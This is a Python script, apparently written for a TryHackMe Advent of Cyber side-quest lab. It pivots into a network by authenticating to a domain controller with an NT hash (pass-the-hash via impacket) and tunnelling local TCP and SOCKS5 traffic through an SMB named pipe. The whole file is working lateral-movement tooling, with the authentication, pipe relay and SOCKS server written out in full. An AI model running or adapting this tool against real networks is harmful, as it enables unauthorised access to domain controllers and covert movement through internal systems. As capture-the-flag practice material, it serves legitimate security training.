#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Local TCP forward through SUMMIT-DC's SMB named pipe (SQ10 lab only)."""

import argparse
from pathlib import Path
import re
import socket
import socketserver
import struct
import threading
import time
import uuid

from impacket.smbconnection import SMBConnection



def open_pipe(settings):
    conn = SMBConnection(settings.dc_name, settings.dc_ip, sess_port=445, timeout=20)
    conn.login(settings.username, "", settings.domain, nthash=settings.nt_hash)
    tid = conn.connectTree("IPC$")
    for attempt in range(40):
        try:
            conn.waitNamedPipe(tid, settings.pipe_path)
            fid = conn.openFile(tid, settings.pipe_path, desiredAccess=0x12019F,
                                creationOption=0x40, fileAttributes=0x80)
            break
        except Exception as exc:
            if not any(code in str(exc) for code in
                       ("STATUS_PIPE_NOT_AVAILABLE", "STATUS_PIPE_BUSY")) or attempt == 39:
                raise
            time.sleep(0.1)
    conn.setTimeout(1000000)
    return conn, tid, fid


def close_pipe(channel):
    if channel is None:
        return
    conn, tid, fid = channel
    try:
        conn.closeFile(tid, fid)
    except Exception:
        pass
    try:
        conn.disconnectTree(tid)
    except Exception:
        pass
    try:
        conn.logoff()
    except Exception:
        pass


def read_pipe(channel, size):
    conn, tid, fid = channel
    return conn.readFile(tid, fid, bytesToRead=size)


def write_pipe(channel, data):
    conn, tid, fid = channel
    for offset in range(0, len(data), 8192):
        conn.writeFile(tid, fid, data[offset:offset + 8192])


class Handler(socketserver.BaseRequestHandler):
    def relay(self, target, connected=None):
        up = down = None
        try:
            settings = self.server.settings
            host = target[0].encode("ascii")
            if len(host) > 255:
                raise ValueError("target hostname too long")
            flow_id = uuid.uuid4().bytes
            up = open_pipe(settings)
            down = open_pipe(settings)
            for channel, role in ((up, 0), (down, 1)):
                hello = b"SQ10" + flow_id + struct.pack("!BBH", role, len(host), target[1]) + host
                write_pipe(channel, hello)
            status = read_pipe(down, 1)
            if status != b"\x00":
                raise RuntimeError("parent could not connect to target")
            print(f"target connected: {target[0]}:{target[1]}", flush=True)
            if connected is not None:
                connected()

            def upload():
                try:
                    while True:
                        chunk = self.request.recv(8192)
                        if not chunk:
                            break
                        write_pipe(up, chunk)
                except (OSError, Exception):
                    pass
                finally:
                    close_pipe(up)

            worker = threading.Thread(target=upload, daemon=True)
            worker.start()
            while True:
                try:
                    chunk = read_pipe(down, 8192)
                except Exception as exc:
                    if "STATUS_PIPE_BROKEN" in str(exc):
                        break
                    raise
                if not chunk:
                    break
                self.request.sendall(chunk)
        except Exception as exc:
            print(f"bridge flow error: {type(exc).__name__}: {exc}", flush=True)
        finally:
            try:
                self.request.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            close_pipe(down)
            if up is not None:
                close_pipe(up)

    def handle(self):
        self.relay(self.server.target)


def recv_exact(sock, length):
    result = bytearray()
    while len(result) < length:
        chunk = sock.recv(length - len(result))
        if not chunk:
            raise EOFError("SOCKS client disconnected")
        result.extend(chunk)
    return bytes(result)


class SocksHandler(Handler):
    def handle(self):
        try:
            version, count = recv_exact(self.request, 2)
            methods = recv_exact(self.request, count)
            if version != 5 or 0 not in methods:
                self.request.sendall(b"\x05\xff")
                return
            self.request.sendall(b"\x05\x00")
            version, command, _, address_type = recv_exact(self.request, 4)
            if version != 5 or command != 1:
                self.request.sendall(b"\x05\x07\x00\x01" + b"\x00" * 6)
                return
            if address_type == 1:
                host = socket.inet_ntoa(recv_exact(self.request, 4))
            elif address_type == 3:
                length = recv_exact(self.request, 1)[0]
                host = recv_exact(self.request, length).decode("ascii")
            else:
                self.request.sendall(b"\x05\x08\x00\x01" + b"\x00" * 6)
                return
            port = struct.unpack("!H", recv_exact(self.request, 2))[0]
            success = b"\x05\x00\x00\x01" + b"\x00" * 6
            self.relay((host, port), lambda: self.request.sendall(success))
        except (EOFError, OSError, ValueError) as exc:
            print(f"SOCKS error: {type(exc).__name__}: {exc}", flush=True)


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--dc-ip", required=True, help="SUMMIT-DC IP from this lab instance")
    parser.add_argument("--dc-name", required=True, help="SUMMIT-DC DNS name")
    parser.add_argument("--username", required=True, help="administrative account")
    parser.add_argument("--domain", required=True, help="administrative account domain")
    parser.add_argument("--nt-hash-file", required=True, type=Path,
                        help="private file containing one NT hash; never printed")
    parser.add_argument("--pipe-name", required=True)
    parser.add_argument("--listen", type=int, help="optional fixed TCP forward port")
    parser.add_argument("--target", help="target host for --listen")
    parser.add_argument("--port", type=int, help="target TCP port for --listen")
    parser.add_argument("--socks", type=int, help="local SOCKS5 port")
    args = parser.parse_args()

    if args.listen is None and args.socks is None:
        parser.error("select --listen or --socks")
    if args.listen is not None and (args.target is None or args.port is None):
        parser.error("--listen requires --target and --port")
    if not re.fullmatch(r"[A-Za-z0-9_-]{1,64}", args.pipe_name):
        parser.error("--pipe-name must use 1-64 ASCII letters, digits, underscore or hyphen")
    if not args.nt_hash_file.is_file():
        parser.error("--nt-hash-file is missing")
    args.nt_hash = args.nt_hash_file.read_text().strip()
    if not re.fullmatch(r"[0-9a-fA-F]{32}", args.nt_hash):
        parser.error("--nt-hash-file must contain one 32-character hexadecimal NT hash")
    for option, port in (("--listen", args.listen), ("--port", args.port), ("--socks", args.socks)):
        if port is not None and not 1 <= port <= 65535:
            parser.error(f"{option} must be between 1 and 65535")
    args.pipe_path = "\\" + args.pipe_name

    servers = []
    try:
        if args.listen is not None:
            server = Server(("127.0.0.1", args.listen), Handler)
            server.target = (args.target, args.port)
            server.settings = args
            servers.append(server)
            print(f"127.0.0.1:{args.listen} -> {args.target}:{args.port}", flush=True)
        if args.socks is not None:
            server = Server(("127.0.0.1", args.socks), SocksHandler)
            server.settings = args
            servers.append(server)
            print(f"SOCKS5 127.0.0.1:{args.socks} -> SUMMIT-DC named pipe", flush=True)
        for server in servers[1:]:
            threading.Thread(target=server.serve_forever, daemon=True).start()
        servers[0].serve_forever()
    finally:
        for server in servers:
            server.server_close()


if __name__ == "__main__":
    main()
